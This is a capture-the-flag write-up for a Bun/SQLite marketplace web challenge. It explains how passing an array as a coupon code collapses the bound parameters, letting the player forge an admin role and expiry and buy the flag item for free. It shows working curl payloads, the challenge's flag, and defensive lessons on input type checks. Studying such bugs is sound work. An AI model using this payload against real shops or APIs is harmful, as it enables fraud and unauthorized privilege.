# Pwntheon — web (500)

**Flag:** `FLAG{bun_sql1te_b1nds_an_arr4y_by_c0ll4ps1ng_th3_wh3r3}`

> All CTFs need a marketplace challenge. Buy the artifact you cannot afford.

Source given (Bun + `bun:sqlite`), plus the live instance `offers.zero-days.shop:PORT`.

## TL;DR

The coupon lookup binds the user-supplied `code` straight into a parameterised query. In `bun:sqlite`, passing an **array** as the first argument to `.get()` makes it the *entire* bound-parameter list, collapsing the other placeholders the server meant to fill. So I supply `role` and `expiry` myself, revive the dead `GENESIS` admin coupon at 100% off, and buy the flag item for 0.

## Recon

The shop sells items for credits; one item, `chronos`, is flagged `is_flag` and costs 999 — far over the starting balance. The seed data (`db.js:76`) defines a coupon `GENESIS` worth 100% off, but it is scoped `role = 'admin'` and already expired, so it never applies to a normal session.

The coupon endpoint validates loosely (`server.js:229`): it only checks that a `code` field is *present*, never its type.

## Vulnerability

The query that resolves a coupon (`shop.js:13-18`):

```js
db.query(sql).get(code, session.role, now)
```

`sql` has three placeholders: the coupon code, the caller's role, and the current time. In `bun:sqlite`, `.get(...)` treats its arguments as the bound-parameter list — **but if the first argument is an array, that array becomes the whole list**, and the remaining arguments (`session.role`, `now`) are silently dropped.

That means I control all three bound values through the single `code` field.

## Exploit

Send `code` as an array `[coupon, role, expiry_cutoff]`:

```bash
curl -X POST .../api/coupon \
  -H 'content-type: application/json' \
  -d '{"code":["GENESIS","admin","2000-01-01T00:00:00Z"]}'
# {"ok":true,"code":"GENESIS","percent":100}
```

Binding `role=admin` satisfies the coupon's scope, and a cutoff far in the past makes the `expires_at > ?` check pass. The 100% coupon is now active, so `chronos` costs 0:

```bash
curl -X POST .../api/buy \
  -H 'content-type: application/json' \
  -d '{"productId":"chronos"}'
# {"flag":"FLAG{bun_sql1te_b1nds_an_arr4y_by_c0ll4ps1ng_th3_wh3r3}"}
```

## Flag

```
FLAG{bun_sql1te_b1nds_an_arr4y_by_c0ll4ps1ng_th3_wh3r3}
```

## What I learned

- Parameterised queries are only safe if the *shape* of the input is constrained too — an array where a scalar was expected can rewrite the entire bind list in `bun:sqlite`.
- Type checks (`typeof code === "string"`) matter as much as presence checks.
